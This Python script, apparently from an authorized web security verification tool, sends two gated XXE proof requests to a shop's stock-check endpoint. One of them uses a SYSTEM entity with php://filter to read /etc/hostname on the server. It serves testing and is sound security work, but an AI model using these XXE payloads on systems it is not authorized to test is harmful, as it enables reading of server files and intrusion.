"""Two decisive XXE tests: internal expansion, then a non-numeric file read.

1. `<!ENTITY udjat "1">` in storeId. The app answers 56 for store 1 and
   "must be a number" for a non-numeric value, so this single request tells us
   whether internal entities are expanded at all.
2. `php://filter/convert.base64-encode/resource=/etc/hostname` as a SYSTEM
   entity. Base64 is never numeric; if the app answers "Store ID must be a
   number" the file WAS read and fed to the check. The response never contains
   the file, so nothing is exfiltrated and no sensitive file is touched.
"""
from __future__ import annotations

import json
import sys
import urllib.error
import urllib.request
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT))
from app import mutation  # noqa: E402

UA = "Udjat/1.2 (authorized verifier; two gated requests)"
URL = "https://ginandjuice.shop/catalog/product/stock"


def send(store_xml: str, use_dtd: str | None, reason: str) -> tuple[int | None, str]:
    dtd = (f'<!DOCTYPE stockCheck [<!ENTITY udjat {use_dtd}>]>\n' if use_dtd else "")
    payload = (
        '<?xml version="1.0" encoding="UTF-8"?>\n' + dtd +
        "<stockCheck><productId>1</productId>"
        f"<storeId>{store_xml}</storeId></stockCheck>\n"
    ).encode()
    if not mutation.permit("POST", URL, payload, reason):
        raise SystemExit("refused by the mutation gate")
    req = urllib.request.Request(URL, data=payload, method="POST",
                                 headers={"Content-Type": "application/xml",
                                          "User-Agent": UA})
    try:
        with urllib.request.urlopen(req, timeout=25) as resp:
            return resp.status, resp.read(2000).decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read(2000).decode("utf-8", "replace")


report = {}
status, text = send("&udjat;", '"1"',
                    "XXE proof: internal entity holds the digit 1 for storeId")
report["internal_entity"] = {"status": status, "body": text[:200]}
print("internal_entity", status, repr(text[:120]))

status, text = send(
    "&udjat;",
    'SYSTEM "php://filter/convert.base64-encode/resource=/etc/hostname"',
    "XXE proof: base64 of /etc/hostname as storeId (numeric check must reject it)")
report["php_filter"] = {"status": status, "body": text[:200]}
print("php_filter", status, repr(text[:120]))

Path("labs/real-world/gj-r12/xxe-proof.json").write_text(
    json.dumps(report, indent=2), encoding="utf-8")
